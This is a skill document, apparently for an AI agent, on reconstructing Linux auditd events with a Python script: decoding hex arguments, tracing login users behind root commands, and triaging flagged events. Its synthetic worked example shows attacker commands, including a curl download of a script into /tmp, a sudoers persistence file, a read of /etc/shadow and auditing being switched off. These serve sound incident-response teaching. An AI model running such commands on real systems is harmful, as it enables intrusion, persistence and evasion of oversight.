---
name: auditd-event-reconstruct
description: Use when you have a raw Linux audit.log (auditd) and must say who ran what, which login user was behind a root command, or what a hex proctitle, cmd or EXECVE argument contains, especially when the log was copied from another machine.
---

# Auditd Event Reconstruct

One action in `audit.log` is several records (`SYSCALL`, `EXECVE`, `CWD`, `PATH`, `PROCTITLE`).
The script joins them, decodes the strings and prints one entry per event. Reading the log with
`grep` goes wrong in these ways:

- **Any string with a space, a quote or a non-ASCII byte is logged as hex.** `grep curl` finds
  nothing when the command was `sh -c "curl ..."`. Quoted `"6964"` is text, bare `6964` is `id`.
- **`a0`-`a3` in `SYSCALL` are register values,** not arguments. The arguments are in `EXECVE`.
- **`uid=0` does not say who it was.** `auid` is the login user and survives `sudo` and `su`.
  `auid=4294967295` means "no login": a daemon, or a shell started by one.
- **Records of parallel events are interleaved, and serials restart at boot.** The event id is time
  plus serial.
- **`ausearch -i` takes user names from the machine it runs on.** On your workstation, uid 1001
  of the server is shown as *your* user 1001.

## When to use

- Incident triage from a copied `/var/log/audit/`.
- Checking that an audit rule (`-k KEY`) records what it should.
- A SIEM shows hex in `proctitle` or `cmd`.

Not for: `auth.log` or journald text, web access logs (`http-log-attack-triage`), or writing audit
rules.

## Inputs

- **All** rotated files of the period (`audit.log`, `audit.log.1`, ...) in one command. An event can be
  split over two files.
- `--passwd FILE`: `/etc/passwd` from the audited host. Not needed with `log_format = ENRICHED`,
  where the names are in the log and are used first.
- Filters: `--auid N` (or `unset`), `--key KEY`, `--flagged`. `--json` prints one object per line.

## Steps

1. Copy the logs and the host's `/etc/passwd` as root. Record `sha256sum` of each file first if
   this may become evidence.
2. Start with the flagged events:

   ```bash
   python3 scripts/audit_events.py --flagged --passwd passwd audit.log.1 audit.log
   ```

   | Flag | Meaning |
   |---|---|
   | `as-root` | a login user other than root acts with euid 0 |
   | `tmp-exec` | the program, or the script given to an interpreter, is in `/tmp`, `/var/tmp`, `/dev/shm` or a memfd |
   | `audit-change` | auditing was turned off, a rule was removed or changed by a login user, or auditd stopped |
   | `incomplete` | arguments are missing from the files you gave |

3. For every login user you find, run again with `--auid N` and without `--flagged` to get the whole
   session.
4. Run `--auid unset --key KEY` for your execve rule. A web server or database user that starts `sh`
   is the usual sign of a web shell, and it has **no flag**, because it is neither root nor in `/tmp`.
5. Look at the end of the log. After an `audit-change` with `audit_enabled=0`, silence is not
   evidence that nothing happened. Continue with other sources (journal, shell history, network logs).

## Expected output

```text
TIME(UTC) #SERIAL TYPE LOGIN-USER as EFFECTIVE-USER ok|FAILED(errno) [flags] key=KEY
    execve|sudo|proctitle: command  (in WORKING-DIR)
    create|delete|normal: absolute path
```

`execve` is the real argument list. `proctitle` is used only when there is no `EXECVE` record: it is
cut at 128 bytes and the process can overwrite it. `sudo` is one string, so argument borders are
unknown. Exit code 0, or 2 if a file cannot be read or has no audit records.

## Worked example

`examples/` holds two rotated logs (synthetic, in the kernel's format) and the host's passwd file.
First, what a text search finds:

```bash
$ cat examples/audit.log.1 examples/audit.log | grep -c curl
0
```

The rebuilt events:

```bash
$ python3 scripts/audit_events.py --passwd examples/passwd examples/audit.log.1 examples/audit.log
2026-03-02T09:14:07.120Z #4211 SYSCALL unset as www-data(33) ok key=exec
    execve: sh -c 'curl -s http://198.51.100.7/a.sh -o /tmp/.x'  (in /var/www/html)
2026-03-02T09:14:07.121Z #4212 USER_CMD alice(1001) ok
    sudo: vi /etc/hosts  (in /home/alice)
2026-03-02T09:14:07.133Z #4213 SYSCALL alice(1001) as root(0) ok [as-root] key=exec
    execve: vi /etc/hosts  (in /home/alice)
2026-03-02T09:14:41.502Z #4290 SYSCALL bob(1002) as root(0) ok [as-root] [tmp-exec] key=exec
    execve: /bin/bash ./.x --user 'bob smith'  (in /tmp)
2026-03-02T09:14:41.560Z #4291 SYSCALL bob(1002) as root(0) ok [as-root] key=sudoers
    proctitle: tee 90-bob  (in /etc/sudoers.d)
    create: /etc/sudoers.d/90-bob
2026-03-02T09:14:42.010Z #4292 SYSCALL bob(1002) as root(0) ok [as-root] key=exec
    execve: bash -c 'echo ZXhhbXBsZSBwYXlsb2FkLCBoYXJtbGVzcyBleGFtcGxlIHBheWxvYWQsIGhhcm1sZXNzIGV4YW1wbGUgcGF5bG9hZCwgaGFybWxlc3MgZXhhbXBsZSBwYXlsb2FkLCBoYXJtbGVzcyA= | base64 -d'  (in /tmp)
2026-03-02T09:14:44.300Z #4293 SYSCALL carol(1003) FAILED(-13) key=shadow
    proctitle: cat /etc/shadow  (in /home/carol)
    normal: /etc/shadow
2026-03-02T09:14:49.007Z #4294 CONFIG_CHANGE bob(1002) ok [audit-change]
    op=set audit_enabled=0 old=1
8 of 8 events
```

How to read it:

- **4211**: the `curl` that grep missed. `www-data` without a login ran a shell from
  `/var/www/html`, so look for a web shell. The command saves to `/tmp/.x`.
- **4212, 4213**: normal work. Alice is known although the second record says `uid=0`.
- **4290**: Bob, as root, ran that same `/tmp/.x`. The arguments only say `./.x`; the `/tmp`
  comes from the `CWD` record. This event starts in `audit.log.1` and ends in `audit.log`.
- **4291**: the same session created a sudoers file. **4292**: one argument that the kernel had split into
  `a2[0]` and `a2[1]`.
- **4293**: Carol was refused (`-13` is EACCES), so nothing was read.
- **4294**: Bob switched auditing off. The log cannot show what came after.

With the newer file alone, a search by key misses event 4290:

```bash
$ python3 scripts/audit_events.py --key exec examples/audit.log
2026-03-02T09:14:42.010Z #4292 SYSCALL 1002 as 0 ok [as-root] key=exec
    execve: bash -c 'echo ZXhhbXBsZSBwYXlsb2FkLCBoYXJtbGVzcyBleGFtcGxlIHBheWxvYWQsIGhhcm1sZXNzIGV4YW1wbGUgcGF5bG9hZCwgaGFybWxlc3MgZXhhbXBsZSBwYXlsb2FkLCBoYXJtbGVzcyA= | base64 -d'  (in /tmp)
1 of 5 events
```

Its `SYSCALL` record, which holds the key, the user and the result, is in the other file.

## Failure cases

- **An event shows `?` as the user.** Its `SYSCALL` record is missing. Add the neighbouring rotated
  file. If there is none, the record was lost: check `auditctl -s` on the host for `lost` above 0.
- **`[incomplete]` although all files are given.** The kernel's backlog overflowed or the disk was
  full. Report the command as partial and do not guess the rest.
- **A user name looks wrong.** The passwd file is from another host or is newer than the log (uids get
  reused). Report the number and check when the account was created.
- **A command decodes to garbage such as `\xad`.** The bytes are not UTF-8. The script shows
  them as `\x..`. Use `--json` and keep the raw record next to your report.
- **No events for a program that surely ran.** Rules only record what they match. Check that an
  execve rule exists for both `arch=b64` and `arch=b32`, and that `auid!=unset` in the rule does not
  exclude daemons, which hides event 4211 completely.
- **`as-root` on hundreds of lines.** One `sudo -i` marks everything below it. Filter with `--auid`
  and read the session from its first event.

## Verify

```bash
$ python3 scripts/audit_events.py --self-test
self-test ok
```

The self-test uses the sample record of the Red Hat Security Guide, hex converted by hand, and
the split format of `kernel/auditsc.c`. To check a single event against the audit tools (any
machine with `ausearch`, no root needed):

```bash
ausearch -i -if audit.log -a 4292
```

`EXECVE` must have the same arguments. ausearch 3.1.2 agreed on all eight events above, except that
it prints split arguments in two parts and used local names for uids 1001 and 1002. Before you put a
finding in a report, find the raw line by its serial (`grep ':4292)' audit.log`) and quote it too.
